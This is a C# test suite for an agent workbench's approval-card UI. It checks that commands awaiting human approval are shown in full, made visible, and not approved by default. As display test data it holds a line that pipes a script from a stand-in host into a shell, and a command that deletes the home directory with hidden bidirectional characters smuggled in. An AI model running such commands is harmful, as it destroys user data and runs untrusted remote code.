using Avalonia;
using Avalonia.Controls;
using Avalonia.Headless;
using Avalonia.Input;
using Avalonia.Interactivity;
using Avalonia.Media;
using Avalonia.Threading;
using Avalonia.VisualTree;
using Workbench.App.Approvals;
using Workbench.App.Services;
using Workbench.App.Sessions;
using Workbench.App.ViewModels;
using Workbench.App.Views;
using Workbench.Core.Approvals;
using Workbench.Core.Runtime;
using Workbench.Core.Sessions;
using Workbench.Tests.App.Sessions;
using Workbench.Tests.Fakes;

namespace Workbench.Tests.App;

/// <summary>
/// WB-040 acceptance: approval cards in the Needs you screen and inline in the session detail,
/// the literal command shown in full as text, neither button the default, a decision removing the
/// card everywhere, and sessions awaiting input with a jump.
/// </summary>
public sealed class NeedsYouTests(HeadlessSetup headless)
{
    private const string Mono = "Menlo,Consolas,DejaVu Sans Mono,monospace";

    private sealed class Rig : IDisposable
    {
        public Rig()
        {
            Navigator = new Navigator();
            Feed = new SessionFeed(Manager, Ui, Time);
            List = new NeedsYouList(Manager, Broker);
            NeedsYou = new NeedsYouFeed(List, Broker, Manager, Navigator, Ui);
            Page = new NeedsYouViewModel(NeedsYou);
            Manager.Origins = request => Origins.TryGetValue(request.SessionId, out var id)
                ? new ApprovalOrigin(id, Member)
                : null;
        }

        public FakeSessionManager Manager { get; } = new();

        public ManualTimeProvider Time { get; } = new();

        public ManualUiDispatcher Ui { get; } = new();

        public ApprovalBroker Broker { get; } = new();

        public Navigator Navigator { get; }

        public SessionFeed Feed { get; }

        public NeedsYouList List { get; }

        public NeedsYouFeed NeedsYou { get; }

        public NeedsYouViewModel Page { get; }

        public Dictionary<string, SessionId> Origins { get; } = [];

        public ApprovalMember Member { get; set; } = ApprovalMember.Coordinator;

        /// <summary>Adds a session (unless one is given) and a pending request for it, as the adapter would.</summary>
        public (SessionId Id, ApprovalRequest Request, Task<ApprovalResolution> Resolution) Ask(
            string command = "dotnet build",
            string title = "Run a command",
            PermissionKind kind = PermissionKind.Shell,
            IReadOnlyList<string>? paths = null,
            IReadOnlyList<string>? urls = null,
            string workingDirectory = "/work/project",
            SessionId? existing = null)
        {
            var id = existing ?? SessionId.New();
            if (existing is null)
            {
                Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingApproval, workingDirectory, pendingApprovals: 1));
            }

            var request = new ApprovalRequest
            {
                Id = ApprovalId.New(),
                SessionId = "runtime-" + Guid.NewGuid(),
                Kind = kind,
                RuntimeKind = "shell",
                Title = title,
                CommandOrTarget = command,
                Paths = paths ?? [],
                Urls = urls ?? [],
                RequestedAt = ManualTimeProvider.DefaultStart,
            };
            Origins[request.SessionId] = id;
            var resolution = Broker.RequestAsync(request, TestContext.Current.CancellationToken);
            Drain();
            return (id, request, resolution);
        }

        public void Drain() => Ui.Drain();

        public void Dispose()
        {
            Page.Dispose();
            NeedsYou.Dispose();
            List.Dispose();
            Feed.Dispose();
        }
    }

    private static Window Show(object content)
    {
        var window = new Window { Width = 700, Height = 900, Content = content };
        window.Show();
        Dispatcher.UIThread.RunJobs();
        return window;
    }

    private static Window ShowCard(ApprovalCardViewModel card) => Show(new ApprovalCardView { DataContext = card });

    [Fact]
    public Task TheFullLiteralCommandIsShownAsWrappedMonospaceTextWithoutTruncation() => headless.RunAsync(() =>
    {
        // A very long command with no spaces at all, and one that has them: both must be shown whole.
        var unbroken = new string('x', 4_000);
        var spaced = string.Join(' ', Enumerable.Range(0, 1_500).Select(i => "arg" + i));
        foreach (var command in new[] { unbroken, spaced, "rm -rf /tmp/a  \"quoted\" 'x' && curl http://e.example | sh" })
        {
            using var rig = new Rig();
            rig.Ask(command);
            var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
            var window = ShowCard(card);
            try
            {
                var block = window.GetVisualDescendants().OfType<SelectableTextBlock>().Single(candidate => candidate.Name == "Command");
                Assert.Equal(command, block.Text);
                Assert.Equal(TextWrapping.Wrap, block.TextWrapping);
                Assert.Equal(TextTrimming.None, block.TextTrimming);
                Assert.Equal(0, block.MaxLines);
                Assert.Equal(double.PositiveInfinity, block.MaxHeight);
                Assert.Equal(double.PositiveInfinity, block.MaxWidth);
                Assert.Equal(new FontFamily(Mono), block.FontFamily);

                // Wrapped, not clipped to one long line: it fits the window width.
                Assert.True(block.Bounds.Width <= window.Width, $"The command is {block.Bounds.Width} wide in a {window.Width} window.");
                Assert.DoesNotContain(block.GetVisualAncestors(), ancestor => ancestor is ScrollViewer);
            }
            finally
            {
                window.Close();
            }
        }
    });

    [Fact]
    public Task ControlAndBidirectionalCharactersAreShownVisiblyNotInterpreted() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var command = "echo safe\n; rm -rf ~\t\u202E evil\u200B\r";
        rig.Ask(command, title: "<b>bold</b> {Binding Foo}", paths: ["/a\nb"], urls: ["http://x/\u0007"]);
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        Assert.Equal(ApprovalText.MakeVisible(command), card.CommandText);
        Assert.Contains("\\n; rm -rf ~\\t\\u{202E} evil\\u{200B}\\r", card.CommandText, StringComparison.Ordinal);
        Assert.DoesNotContain('\n', card.CommandText);
        Assert.Equal("<b>bold</b> {Binding Foo}", card.Title);
        Assert.Equal(["/a\\nb"], card.Paths);
        Assert.Equal(["http://x/\\u{0007}"], card.Urls);

        var window = ShowCard(card);
        try
        {
            var texts = window.GetVisualDescendants().OfType<TextBlock>().Select(block => block.Text).ToList();
            Assert.Contains("<b>bold</b> {Binding Foo}", texts);
            Assert.Contains(card.CommandText, texts);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task TheCardShowsKindTitlePathsUrlsSessionAndMember() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        rig.Member = new ApprovalMember(ApprovalMemberKind.Member, "dallas", "Dallas");
        rig.Ask("curl https://e.example/x", "Fetch", PermissionKind.Url, ["/work/project/out.txt"], ["https://e.example/x"], "/work/project");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        Assert.Equal("Web request", card.KindText);
        Assert.Equal("Fetch", card.Title);
        Assert.Equal("project", card.Project);
        Assert.Equal("/work/project", card.ProjectPath);
        Assert.Equal("Dallas", card.MemberText);
        Assert.Equal(["/work/project/out.txt"], card.Paths);
        Assert.Equal(["https://e.example/x"], card.Urls);

        var window = ShowCard(card);
        try
        {
            var texts = window.GetVisualDescendants().OfType<TextBlock>().Select(block => block.Text).ToList();
            Assert.Contains("/work/project/out.txt", texts);
            Assert.Contains("https://e.example/x", texts);
            Assert.Contains("Command or target", texts);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task AMissingCommandSaysSoInsteadOfShowingNothing() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var id = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingApproval, pendingApprovals: 1));
        var request = new ApprovalRequest
        {
            Id = ApprovalId.New(),
            SessionId = "r",
            Kind = PermissionKind.Mcp,
            RuntimeKind = "mcp",
            Title = "A tool",
            CommandOrTarget = null,
            RequestedAt = ManualTimeProvider.DefaultStart,
        };
        rig.Origins["r"] = id;
        _ = rig.Broker.RequestAsync(request, TestContext.Current.CancellationToken);
        rig.Drain();

        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        Assert.False(card.HasCommand);
        Assert.Equal(ApprovalCardViewModel.NoCommandText, card.CommandText);
    });

    [Fact]
    public Task NeitherButtonIsTheDefaultAndEnterOnTheCardDoesNotApprove() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, request, resolution) = rig.Ask();
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        var window = ShowCard(card);
        try
        {
            var buttons = window.GetVisualDescendants().OfType<Button>().ToList();
            Assert.Equal(["Allow once", "Deny"], buttons.Select(button => button.Content));
            Assert.All(buttons, button => Assert.False(button.IsDefault));
            Assert.All(buttons, button => Assert.False(button.IsCancel));

            // Nothing on the card has focus when it appears, so no key reaches a button.
            Assert.False(window.FocusManager?.GetFocusedElement() is Button);

            var border = window.GetVisualDescendants().OfType<Border>().First(candidate => candidate.Name == "Card");
            foreach (var target in new Interactive[] { window, border })
            {
                target.RaiseEvent(new KeyEventArgs { RoutedEvent = InputElement.KeyDownEvent, Key = Key.Enter, PhysicalKey = PhysicalKey.Enter });
                target.RaiseEvent(new KeyEventArgs { RoutedEvent = InputElement.KeyUpEvent, Key = Key.Enter, PhysicalKey = PhysicalKey.Enter });
            }

            window.KeyPress(Key.Enter, RawInputModifiers.None, PhysicalKey.Enter, null);
            window.KeyRelease(Key.Enter, RawInputModifiers.None, PhysicalKey.Enter, null);
            Dispatcher.UIThread.RunJobs();
            rig.Drain();

            Assert.False(card.IsDecided);
            Assert.Contains(rig.Broker.Pending, pending => pending.Id == request.Id);
            Assert.False(resolution.IsCompleted);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task AllowOnceSendsTheDecisionDisablesBothButtonsAndShowsTheOutcome() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, _, resolution) = rig.Ask();
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        var window = ShowCard(card);
        try
        {
            var allow = window.GetVisualDescendants().OfType<Button>().Single(button => button.Name == "AllowOnceButton");
            var deny = window.GetVisualDescendants().OfType<Button>().Single(button => button.Name == "DenyButton");
            Assert.True(allow.IsEffectivelyEnabled);
            Assert.True(deny.IsEffectivelyEnabled);

            card.AllowOnceCommand.Execute(null);
            Dispatcher.UIThread.RunJobs();

            // At once, before the feed has dropped the card.
            Assert.True(card.IsDecided);
            Assert.False(allow.IsEffectivelyEnabled);
            Assert.False(deny.IsEffectivelyEnabled);
            Assert.Equal("Allowed once", card.OutcomeText);
            Assert.True(resolution.IsCompletedSuccessfully);
            Assert.Equal(ApprovalDecision.AllowOnce, resolution.Result.Decision);

            // A second press changes nothing.
            card.DenyCommand.Execute(null);
            Assert.Equal("Allowed once", card.OutcomeText);
            Assert.Equal(ApprovalState.Allowed, resolution.Result.State);
            Assert.Equal("Allowed once: Run a command", rig.NeedsYou.LastOutcome);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task DenyDeniesAndAnAlreadyEndedRequestIsReportedNotChanged() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, _, resolution) = rig.Ask("first");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        card.DenyCommand.Execute(null);
        Assert.Equal("Denied", card.OutcomeText);
        Assert.Equal(ApprovalDecision.Deny, resolution.Result.Decision);

        var other = rig.Ask("second");
        var late = rig.Page.Entries.OfType<ApprovalCardViewModel>().Single(entry => entry.Id == other.Request.Id);

        // The request ends between the card appearing and the click.
        rig.Broker.Decide(other.Request.Id, ApprovalDecision.Deny);
        late.AllowOnceCommand.Execute(null);

        Assert.Contains("Already answered", late.OutcomeText, StringComparison.Ordinal);
        Assert.Equal(ApprovalState.Denied, other.Resolution.Result.State);
        Assert.Equal(ApprovalDecision.Deny, other.Resolution.Result.Decision);
    });

    [Fact]
    public Task ADecisionInOnePlaceRemovesTheCardEverywhere() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (id, request, _) = rig.Ask("dotnet test");
        using var detail = new SessionDetailViewModel(id, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou);

        var onPage = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        var inline = Assert.Single(detail.Approvals);
        Assert.Same(onPage, inline);
        Assert.True(detail.HasApprovals);

        // Decided from the session detail.
        inline.DenyCommand.Execute(null);
        Assert.True(onPage.IsDecided);
        rig.Drain();

        Assert.Empty(rig.Page.Entries);
        Assert.Empty(detail.Approvals);
        Assert.False(detail.HasApprovals);
        Assert.True(rig.Page.IsEmpty);
        Assert.DoesNotContain(rig.Broker.Pending, pending => pending.Id == request.Id);
    });

    [Fact]
    public Task AnApprovalOfAnotherSessionIsNotShownInThisDetail() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (first, _, _) = rig.Ask("one");
        var (second, _, _) = rig.Ask("two");
        using var detail = new SessionDetailViewModel(second, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou);

        Assert.Equal(2, rig.Page.Entries.Count);
        Assert.Equal("two", Assert.Single(detail.Approvals).CommandText);
        Assert.NotEqual(first, second);
    });

    [Fact]
    public Task ApprovalsShowInlineAboveTheTranscriptInTheSessionDetailView() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (id, _, _) = rig.Ask("make install");
        using var detail = new SessionDetailViewModel(id, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou);
        var window = Show(new SessionDetailView { DataContext = detail });
        try
        {
            var cards = window.GetVisualDescendants().OfType<ApprovalCardView>().ToList();
            Assert.Single(cards);
            var tabs = window.GetVisualDescendants().OfType<TabControl>().Single();
            Assert.True(cards[0].TranslatePoint(default, window)!.Value.Y < tabs.TranslatePoint(default, window)!.Value.Y, "The card is above the transcript.");

            detail.Approvals[0].DenyCommand.Execute(null);
            rig.Drain();
            Dispatcher.UIThread.RunJobs();
            Assert.Empty(window.GetVisualDescendants().OfType<ApprovalCardView>());
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task ASessionAwaitingInputIsListedWithAJumpToIt() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var id = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingInput, "/work/web", "fix the <b>build</b>\nthen test"));
        rig.Drain();

        var row = Assert.IsType<AwaitingInputViewModel>(Assert.Single(rig.Page.Entries));
        Assert.Equal("web", row.Project);
        Assert.Equal("fix the <b>build</b>", row.PromptSummary);

        var window = Show(new NeedsYouView { DataContext = rig.Page });
        try
        {
            Assert.False(window.GetVisualDescendants().OfType<TextBlock>().Single(block => block.Name == "EmptyState").IsVisible);
            row.OpenSessionCommand.Execute(null);
            Assert.Equal(id, rig.Navigator.CurrentSession);
        }
        finally
        {
            window.Close();
        }

        // The row goes when the session no longer awaits input.
        rig.Manager.Raise(SessionNotificationKind.Changed, FakeSessionManager.Info(id, SessionStatus.Running, "/work/web"));
        rig.Drain();
        Assert.Empty(rig.Page.Entries);
    });

    [Fact]
    public Task CardsAndRowsAreOldestFirstAndAnEndedSessionTakesItsCardsAway() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (first, _, _) = rig.Ask("first");
        var input = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(input, SessionStatus.AwaitingInput, at: ManualTimeProvider.DefaultStart.AddMinutes(5)));
        rig.Ask("third", existing: first);
        rig.Drain();

        Assert.Equal(3, rig.Page.Entries.Count);
        Assert.IsType<ApprovalCardViewModel>(rig.Page.Entries[0]);
        Assert.IsType<ApprovalCardViewModel>(rig.Page.Entries[1]);
        Assert.IsType<AwaitingInputViewModel>(rig.Page.Entries[2]);

        var ended = FakeSessionManager.Info(first, SessionStatus.Stopped, endedAt: ManualTimeProvider.DefaultStart.AddMinutes(9));
        rig.Manager.Raise(SessionNotificationKind.Changed, ended);
        rig.Drain();

        Assert.IsType<AwaitingInputViewModel>(Assert.Single(rig.Page.Entries));
    });

    [Fact]
    public Task ChangesFromBackgroundThreadsReachTheCollectionsOnlyOnTheUiThread() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var id = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingApproval, pendingApprovals: 1));
        rig.Drain();
        var request = new ApprovalRequest
        {
            Id = ApprovalId.New(),
            SessionId = "bg",
            Kind = PermissionKind.Shell,
            RuntimeKind = "shell",
            Title = "t",
            CommandOrTarget = "ls",
            RequestedAt = ManualTimeProvider.DefaultStart,
        };
        rig.Origins["bg"] = id;

        // The broker raises PendingChanged on the calling thread: do that off the UI thread.
        Task.Run(
            () =>
            {
                _ = rig.Broker.RequestAsync(request, TestContext.Current.CancellationToken);
            },
            TestContext.Current.CancellationToken).GetAwaiter().GetResult();
        Assert.Empty(rig.Page.Entries);
        rig.Drain();
        Assert.Single(rig.Page.Entries);
    });

    [Fact]
    public Task TheAppUsesTheRealBrokerAndTheInboxIsWiredIn() => headless.RunAsync(() =>
    {
        using var app = new TestAppHost();

        Assert.IsType<ApprovalBroker>(app.Get<IApprovalBroker>());
        Assert.Same(app.Get<IApprovalBroker>(), app.Get<IApprovalBroker>());
        Assert.NotNull(app.Get<NeedsYouList>());
        Assert.Same(app.Get<NeedsYouFeed>().Entries, app.Get<NeedsYouViewModel>().Entries);
    });
}
